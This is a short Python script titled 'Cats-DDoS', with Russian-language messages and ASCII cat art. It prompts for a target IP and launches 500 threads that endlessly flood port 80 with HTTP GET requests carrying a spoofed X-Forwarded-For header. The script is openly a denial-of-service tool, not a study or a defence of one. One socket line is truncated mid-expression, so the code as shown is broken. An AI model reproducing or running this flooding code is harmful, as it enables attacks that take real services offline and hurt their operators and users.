# Cats-DDoS
print("DDoS атака котиками")
def get_cat():
    return r'''
╱|、　　　　　　
(˚ˎ 。7　  　　
|、˜〵　　　　　
じしˍ,)ノ
'''

print("Начало программы")
print(get_cat())
import socket
import threading
import os

target = input("Enter target IP: ")
port = 80
fake_ip = "182.21.20.32"

def attack():
    while True:
        try:
            s = socket.socket(socket.AF_INET, soc>
            s.connect((target, port))
            s.sendto((
                f"GET / HTTP/1.1\r\n"
                f"Host: {target}\r\n"
                f"X-Forwarded-For: {fake_ip}\r\n"
                f"\r\n"
            ).encode('ascii'), (target, port))
            s.close()
        except:
            pass

for i in range(500):
    thread = threading.Thread(target=attack)
    thread.daemon = True
    thread.start()
